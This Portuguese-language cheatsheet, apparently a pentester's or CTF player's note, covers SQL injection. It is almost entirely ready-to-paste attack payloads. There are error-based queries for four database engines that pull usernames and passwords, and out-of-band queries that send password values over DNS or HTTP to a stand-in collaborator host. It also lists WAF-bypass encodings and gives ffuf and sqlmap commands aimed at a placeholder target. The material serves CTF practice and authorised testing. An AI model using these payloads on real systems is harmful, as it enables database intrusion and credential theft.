---
tipo: cheatsheet
categoria:
ferramenta_tecnologia:
tags:
  - cheatsheet
criado:
  "{ date }":
atualizado:
  "{ date }":
status: rascunho
---
# SQL Injection — Error-based, Out-of-band & Bypass de WAF/Filtros

## Contexto de Uso

> Error-based: a aplicação mostra erro de SQL na tela — você usa o PRÓPRIO erro como canal pra vazar dado (mais rápido que blind). Out-of-band: nem erro nem comportamento ajudam, então você faz o banco "ligar" pra você (DNS/HTTP) de outro jeito. Bypass: quando um WAF/filtro está barrando suas palavras-chave.

## Quando usar isso

```
- Error-based: app mostra stack trace / erro SQL na resposta (ouro puro pra CTF)
- Out-of-band: rede isolada, sem erro, sem diferença visível, sem delay confiável
- Bypass: WAF bloqueando 'UNION', 'SELECT', espaço, aspas, etc.
```

---

## Error-based

### MySQL — funções clássicas que forçam erro com dado embutido

```sql
-- extractvalue (erro de XPath, vaza até 32 chars por vez)
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))--
' AND extractvalue(1,concat(0x7e,(SELECT database())))--

-- updatexml (mesma ideia, outro XPath)
' AND updatexml(1,concat(0x7e,(SELECT user())),1)--

-- floor/rand/group by (erro de chave duplicada — clássico CTF)
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT version()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--
```

**Extrair tabela/coluna via error-based (MySQL):**

```sql
' AND extractvalue(1,concat(0x7e,(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 1)))--

' AND extractvalue(1,concat(0x7e,(SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users')))--

' AND extractvalue(1,concat(0x7e,(SELECT CONCAT(username,0x3a,password) FROM users LIMIT 1)))--
```

### PostgreSQL

```sql
' AND CAST((SELECT version()) AS int)--
' AND 1=CAST((SELECT current_database()) AS int)--
```

### MSSQL

```sql
' AND 1=CONVERT(int,(SELECT @@version))--
' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--
```

### Oracle

```sql
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE rownum=1))--
' AND (SELECT UPPER(XMLType(CHR(60)||CHR(58)||(SELECT banner FROM v$version WHERE rownum=1)||CHR(62))) FROM dual) IS NOT NULL--
```

---

## Out-of-band (OOB) — quando nada mais funciona

Força o banco a fazer uma **requisição DNS/HTTP pra fora**, que você monitora com Burp Collaborator (igual no SSRF).

### MySQL (via LOAD_FILE/UNC path — Windows)

```sql
' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT password FROM users LIMIT 1),'.seu-collaborator.net\\a'))--
```

### MSSQL (xp_dirtree / xp_fileexist — clássico de CTF com MSSQL)

```sql
'; EXEC master..xp_dirtree '\\'+(SELECT TOP 1 password FROM users)+'.seu-collaborator.net\a'--

'; DECLARE @data VARCHAR(1024); SELECT @data=(SELECT TOP 1 password FROM users);
EXEC('master..xp_dirtree "\\'+@data+'.seu-collaborator.net\a"')--
```

### Oracle (UTL_HTTP / UTL_INADDR — faz requisição HTTP direto)

```sql
' AND UTL_INADDR.get_host_address((SELECT banner FROM v$version WHERE rownum=1)||'.seu-collaborator.net')--

' AND 1=UTL_HTTP.REQUEST('http://'||(SELECT password FROM users WHERE rownum=1)||'.seu-collaborator.net')--
```

### PostgreSQL (copy to program — se tiver superuser)

```sql
'; COPY (SELECT '') TO PROGRAM 'nslookup '||(SELECT password FROM users LIMIT 1)||'.seu-collaborator.net'--
```

**Confirmar OOB:** monitora o painel do Burp Collaborator — se chegar consulta DNS com o dado embutido no subdomínio, você leu o dado sem nunca ver resposta na tela.

---

## Bypass de WAF / Filtros

### Espaço bloqueado

```sql
/**/        → comentário no lugar de espaço
%20         → encoded
%0a         → newline (funciona em muitos parsers)
%09         → tab
+           → em query string (as vezes vira espaço)
(           → parênteses às vezes dispensam espaço: UNION(SELECT(1),(2),(3))
```

### Palavras-chave bloqueadas (UNION, SELECT, OR, AND...)

```sql
-- Case variation (filtro case-sensitive)
UnIoN SeLeCt

-- Comentário no meio da palavra (bypass de regex simples)
UN/**/ION SEL/**/ECT

-- Double keyword (quando o filtro remove a palavra 1x só, sem loop)
UNIunionON SELselectECT

-- Equivalentes pra OR / AND
OR  → ||  (MySQL, Oracle, PostgreSQL)
AND → &&  (MySQL)

-- Equivalente pra = 
= 1   → LIKE 1   ou   IN(1)   ou  BETWEEN 0 AND 2
```

### Aspas bloqueadas/filtradas

```sql
-- usar hex em vez de string literal
'admin' → 0x61646d696e

-- usar CHAR() (MySQL)
'admin' → CHAR(97,100,109,105,110)
```

### Comentário bloqueado (-- ou #)

```sql
-- fechar a query sem comentário, balanceando parênteses manualmente
' OR '1'='1
' OR 1=1 OR '1'='1
```

### WAF genérico — técnicas gerais

```sql
-- Buffer overflow no WAF (manda muito lixo antes do payload real)
?id=1 AAAAAAAAAAAAAAAAAAAAAAAAAAAA... UNION SELECT...

-- HTTP Parameter Pollution (duplica o parâmetro)
?id=1&id=2' UNION SELECT...

-- Trocar método (WAF só filtra GET, tenta POST ou vice-versa)

-- Encoding em camadas (URL encode + Unicode)
%2553%2545%254c%2545%2543%2554  (double encode de SELECT)
```

### Testar bypass com ffuf (fuzzar várias variações de keyword)

```bash
echo -e "UNION SELECT\nUnIoN SeLeCt\nUN/**/ION SEL/**/ECT\nUNI%0aON SEL%0aECT" > waf_bypass.txt

ffuf -u "http://alvo/produto?id=1 FUZZ 1,2,3--" \
  -w waf_bypass.txt \
  -mc 200 -ac
```

---

## Extras úteis

**Checklist rápido quando WAF bloqueia tudo:**

```
1. Testa case variation primeiro (mais simples, resolve muito filtro ruim)
2. Troca espaço por /**/ ou %0a
3. Troca aspas por hex/CHAR()
4. Se nada funciona, tenta HTTP Parameter Pollution
5. Em último caso, muda de técnica (error-based → blind, se WAF só olha a resposta)
```

**sqlmap com tamper scripts (pula direto pro bypass automatizado):**

```bash
sqlmap -u "http://alvo/produto?id=1" --batch --tamper=space2comment,charencode
sqlmap -u "http://alvo/produto?id=1" --batch --tamper=between,randomcase
```

---

## Tenho Acesso o que procurar??

- [[SQL Injection - Fundamentos e UNION]]
- [[SQL Injection - Blind]]
- [[Linux - Locais Críticos]]

---

#cheatsheet #{{categoria}}